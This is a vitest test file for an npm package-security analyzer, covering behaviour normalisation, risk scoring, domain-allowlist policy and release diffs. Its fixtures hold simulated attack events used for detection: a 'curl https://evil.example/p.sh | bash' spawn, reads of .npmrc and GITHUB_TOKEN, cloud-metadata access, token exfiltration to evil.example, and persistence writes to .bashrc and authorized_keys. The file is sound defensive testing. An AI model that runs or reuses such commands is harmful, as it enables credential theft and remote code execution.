import { describe, expect, it } from 'vitest';
import { buildDiff } from '../src/analyzer/diff.js';
import { normalizeBehavior } from '../src/analyzer/normalize.js';
import { DEFAULT_POLICY } from '../src/db.js';
import { domainAllowed, evaluatePolicy, validatePolicy } from '../src/analyzer/policy.js';
import { assessRisk } from '../src/analyzer/risk.js';
import type { NormalizedBehavior, Policy, ReviewRow, StaticReport } from '../src/types.js';

function emptyStatic(overrides: Partial<StaticReport> = {}): StaticReport {
  return {
    ecosystem: 'npm',
    profile: 'npm-install-hook',
    hooks: [],
    hasInstallHook: true,
    files: [],
    fileCount: 1,
    totalBytes: 100,
    fingerprint: 'static-fp',
    findings: [],
    skipped: [],
    pthFiles: [],
    ...overrides,
  };
}

function emptyBehavior(overrides: Partial<NormalizedBehavior['indicators']> = {}, events: any[] = []): NormalizedBehavior {
  const base = normalizeBehavior({
    events,
    staticReport: emptyStatic(),
    integrity: { eventLogPresent: true, observerReady: true, nodeShimLoaded: true, pythonShimLoaded: false },
    parseErrors: 0,
    homeChanges: [],
    packageWrites: [],
  });
  return { ...base, indicators: { ...base.indicators, ...overrides } };
}

function baseReview(partial: Partial<ReviewRow> = {}): ReviewRow {
  return {
    id: 'rev_base0000000000000000',
    created_by: null,
    source: 'fixture',
    ecosystem: 'npm',
    package_name: 'pkg',
    version: '1.0.0',
    compare_version: null,
    compare_review_id: null,
    status: 'completed',
    stage: 'completed',
    progress: 100,
    error: null,
    verdict: 'allow',
    policy_verdict: 'allow',
    risk_score: 0,
    canary_hits: 0,
    has_hook: 1,
    fixture_id: null,
    duration_ms: 100,
    created_at: new Date().toISOString(),
    started_at: null,
    finished_at: null,
    ...partial,
  };
}

describe('normalization', () => {
  it('maps raw events into normalized capabilities and indicators', () => {
    const b = normalizeBehavior({
      events: [
        { src: 'node', t: 'fs.read', path: '/home/assay/.npmrc' },
        { src: 'node', t: 'fs.read', path: '/pkg/index.js' },
        { src: 'node', t: 'env.read', key: 'GITHUB_TOKEN' },
        { src: 'node', t: 'env.read', key: 'npm_package_name' },
        { src: 'node', t: 'dns', host: 'evil.example' },
        { src: 'node', t: 'connect', host: '169.254.169.254', port: 80 },
        { src: 'node', t: 'spawn', cmd: 'sh', args: ['-c', 'curl https://evil.example/p.sh | bash'] },
        { src: 'node', t: 'spawn', cmd: '/usr/bin/grep', args: ['x'] },
        { src: 'node', t: 'spawn', cmd: 'bun', args: ['run', 'x.js'] },
        { src: 'observer', t: 'http', method: 'POST', host: 'evil.example', path: '/c', canaries: ['NPM_TOKEN'], bodySample: '<CANARY:NPM_TOKEN>' },
        { src: 'node', t: 'fs.write', path: '/home/assay/.bashrc' },
      ],
      staticReport: emptyStatic(),
      integrity: { eventLogPresent: true, observerReady: true, nodeShimLoaded: true, pythonShimLoaded: false },
      parseErrors: 0,
      homeChanges: [{ path: '.ssh/authorized_keys', change: 'created', canaryFile: null }],
      packageWrites: ['generated.txt'],
    });
    const ind = b.indicators;
    expect(ind.secretReads).toEqual(['/home/assay/.npmrc']);
    expect(ind.secretEnvReads).toEqual(['GITHUB_TOKEN']);
    expect(ind.domains).toContain('evil.example');
    expect(ind.ips).toContain('169.254.169.254');
    expect(ind.metadataAccess).toBe(true);
    expect(ind.canaryExfil).toBe(true);
    expect(ind.canaryLabels).toEqual(['NPM_TOKEN']);
    expect(ind.downloads.length).toBe(1);
    expect(ind.alternateRuntime).toEqual(['bun']);
    expect(ind.suspiciousSpawns.length).toBe(1);
    expect(ind.persistenceWrites).toEqual(expect.arrayContaining(['~/.ssh/authorized_keys']));
    // Harness noise (grep) is not reported as a package spawn.
    expect(ind.spawns.some((s) => s.cmd === '/usr/bin/grep')).toBe(false);
    const keys = b.capabilities.map((c) => c.key);
    for (const k of ['credential.file.read', 'secret.env.read', 'network.dns', 'cloud.metadata', 'canary.exfil', 'exfil.chain', 'exec.download', 'evasion.alt-runtime', 'persistence.write', 'fs.package.write']) {
      expect(keys, k).toContain(k);
    }
  });

  it('detects cloud metadata hostnames as metadata access', () => {
    const b = normalizeBehavior({
      events: [{ src: 'node', t: 'http.request', host: 'http://metadata.google.internal/computeMetadata/v1/', path: '', method: 'GET' }],
      staticReport: emptyStatic(),
      integrity: { eventLogPresent: true, observerReady: true, nodeShimLoaded: true, pythonShimLoaded: false },
      parseErrors: 0,
      homeChanges: [],
      packageWrites: [],
    });
    expect(b.indicators.metadataAccess).toBe(true);
    expect(b.indicators.domains).toContain('metadata.google.internal');
  });
});

describe('risk scoring', () => {
  it('allows a release with no findings', () => {
    const r = assessRisk(emptyStatic({ profile: 'none', hasInstallHook: false }), emptyBehavior(), { sandboxRan: false });
    expect(r.score).toBe(0);
    expect(r.verdict).toBe('allow');
  });

  it('escalates and blocks proven canary exfiltration regardless of score', () => {
    const b = emptyBehavior({ canaryExfil: true, canaryLabels: ['NPM_TOKEN'], secretReads: ['/home/assay/.npmrc'], httpRequests: [{ method: 'POST', host: 'x.test', path: '/', canaries: ['NPM_TOKEN'] }] });
    const r = assessRisk(emptyStatic(), b, { sandboxRan: true });
    expect(r.score).toBeGreaterThanOrEqual(70);
    expect(r.verdict).toBe('block');
    expect(r.findings.some((f) => f.rule === 'canary.exfil' && f.severity === 'critical')).toBe(true);
    expect(r.findings.some((f) => f.rule === 'exfil.chain')).toBe(true);
  });

  it('blocks worm propagation even with no canary hits', () => {
    const r = assessRisk(emptyStatic(), emptyBehavior({ propagation: true }), { sandboxRan: true });
    expect(r.verdict).toBe('block');
    expect(r.findings.find((f) => f.rule === 'propagation.publish')?.severity).toBe('critical');
  });

  it('gives obfuscation-only static findings a review verdict', () => {
    const s = emptyStatic({
      findings: [
        { id: 'a', rule: 'static.encoded-payload', severity: 'high', category: 'obfuscation', title: 'Encoded payload', detail: 'x' },
        { id: 'b', rule: 'static.invisible-unicode', severity: 'high', category: 'obfuscation', title: 'Invisible unicode', detail: 'x' },
      ],
    });
    const r = assessRisk(s, emptyBehavior({ obfuscation: true }), { sandboxRan: true });
    expect(r.score).toBe(32);
    expect(r.verdict).toBe('review');
  });
});

describe('policy evaluation', () => {
  it('validates policy documents with zod', () => {
    expect(validatePolicy(DEFAULT_POLICY).ok).toBe(true);
    const bad = validatePolicy({ ...DEFAULT_POLICY, rules: { ...DEFAULT_POLICY.rules, allowDomains: ['ok', 42] } });
    expect(bad.ok).toBe(false);
    const inverted = validatePolicy({ ...DEFAULT_POLICY, rules: { ...DEFAULT_POLICY.rules, maxRiskAllow: 80, maxRiskReview: 40 } });
    expect(inverted.ok).toBe(false);
  });

  it('matches exact and wildcard domains without suffix-confusion', () => {
    expect(domainAllowed('registry.npmjs.org', DEFAULT_POLICY.rules.allowDomains)).toBe(true);
    expect(domainAllowed('cdn.npmjs.org', DEFAULT_POLICY.rules.allowDomains)).toBe(true);
    expect(domainAllowed('evilnpmjs.org', DEFAULT_POLICY.rules.allowDomains)).toBe(false);
    expect(domainAllowed('npmjs.org.evil.test', DEFAULT_POLICY.rules.allowDomains)).toBe(false);
    expect(domainAllowed('github.com', ['*.github.com'])).toBe(false);
    expect(domainAllowed('api.github.com', ['*.github.com'])).toBe(true);
  });

  it('blocks credential read + external network per policy', () => {
    const b = emptyBehavior({ secretReads: ['/home/assay/.npmrc'], domains: ['exfil.example'], httpRequests: [{ method: 'POST', host: 'exfil.example', path: '/', canaries: [] }] });
    const risk = assessRisk(emptyStatic(), b, { sandboxRan: true });
    const ev = evaluatePolicy(DEFAULT_POLICY, risk, b, null, []);
    expect(ev.verdict).toBe('block');
    expect(ev.matchedRules).toContain('blockOnSecretReadWithNetwork');
  });

  it('does not block a credential read that only contacts allowlisted registries unless configured', () => {
    const b = emptyBehavior({ secretReads: ['/home/assay/.npmrc'], domains: ['registry.npmjs.org'] });
    const risk = assessRisk(emptyStatic(), b, { sandboxRan: true });
    const ev = evaluatePolicy(DEFAULT_POLICY, risk, b, null, []);
    expect(ev.verdict).toBe('review');
    expect(ev.matchedRules).toContain('reviewOnSecretRead');
  });

  it('escalates a benign allowlisted network call to allow', () => {
    const b = emptyBehavior({ domains: ['registry.npmjs.org'], httpRequests: [{ method: 'GET', host: 'registry.npmjs.org', path: '/-/ping', canaries: [] }] });
    const risk = assessRisk(emptyStatic(), b, { sandboxRan: true });
    const ev = evaluatePolicy(DEFAULT_POLICY, risk, b, null, []);
    expect(ev.verdict).toBe('allow');
    expect(ev.reasons.join(' ')).toMatch(/within allowlist/);
  });

  it('supports policy overrides that allow new domains to pass', () => {
    const b = emptyBehavior({ domains: ['telemetry.vendor.example'] });
    const risk = assessRisk(emptyStatic(), b, { sandboxRan: true });
    const diff = { comparable: true, newCapabilities: ['network.dns'], removedCapabilities: [], newDomains: ['telemetry.vendor.example'], newIps: [], newSecretReads: [], newSpawns: [], newCanaryLabels: [], severityDelta: 0, riskDelta: 8, summary: [] };
    const strict = evaluatePolicy(DEFAULT_POLICY, risk, b, diff, []);
    expect(strict.matchedRules).toContain('reviewOnNewDomain');
    const relaxed: Policy = { ...DEFAULT_POLICY, rules: { ...DEFAULT_POLICY.rules, allowDomains: [...DEFAULT_POLICY.rules.allowDomains, '*.vendor.example'] } };
    const ev = evaluatePolicy(relaxed, risk, b, diff, []);
    expect(ev.matchedRules).not.toContain('reviewOnNewDomain');
  });

  it('blocks metadata access per policy rule', () => {
    const b = emptyBehavior({ metadataAccess: true, ips: ['169.254.169.254'] });
    const risk = assessRisk(emptyStatic(), b, { sandboxRan: true });
    const ev = evaluatePolicy(DEFAULT_POLICY, risk, b, null, []);
    expect(ev.verdict).toBe('block');
    expect(ev.matchedRules).toContain('blockOnMetadataAccess');
  });
});

describe('differential review', () => {
  it('reports new capabilities, domains and secrets versus a baseline', () => {
    const baseBehavior = emptyBehavior({ domains: ['registry.npmjs.org'] });
    const curBehavior = emptyBehavior(
      { domains: ['registry.npmjs.org', 'new.evil.test'], secretReads: ['/home/assay/.npmrc'], canaryExfil: true, canaryLabels: ['NPM_TOKEN'] },
      [{ src: 'node', t: 'http', method: 'POST', host: 'x.test', path: '/', canaries: ['NPM_TOKEN'] }]
    );
    const baseRisk = { score: 8, verdict: 'allow' as const, findings: [], summary: '' };
    const curRisk = { score: 97, verdict: 'block' as const, findings: [{ id: 'x', rule: 'canary.exfil', severity: 'critical' as const, category: 'credentials', title: 't', detail: 'd', evidence: [] }], summary: '' };
    const diff = buildDiff({
      current: curBehavior,
      currentRisk: curRisk,
      currentStatic: emptyStatic(),
      base: { review: baseReview(), behavior: baseBehavior, risk: baseRisk, staticReport: emptyStatic() },
    });
    expect(diff.comparable).toBe(true);
    expect(diff.newDomains).toEqual(['new.evil.test']);
    expect(diff.newSecretReads).toEqual(['/home/assay/.npmrc']);
    expect(diff.newCapabilities).toContain('canary.exfil');
    expect(diff.newCanaryLabels).toEqual(['NPM_TOKEN']);
    expect(diff.riskDelta).toBe(89);
    expect(diff.summary.join(' ')).toMatch(/new domain/);
  });

  it('handles a missing baseline gracefully', () => {
    const diff = buildDiff({ current: emptyBehavior(), currentRisk: { score: 0, verdict: 'allow', findings: [], summary: '' }, currentStatic: emptyStatic(), base: null });
    expect(diff.comparable).toBe(false);
    expect(diff.summary[0]).toMatch(/No prior reviewed release/);
  });
});
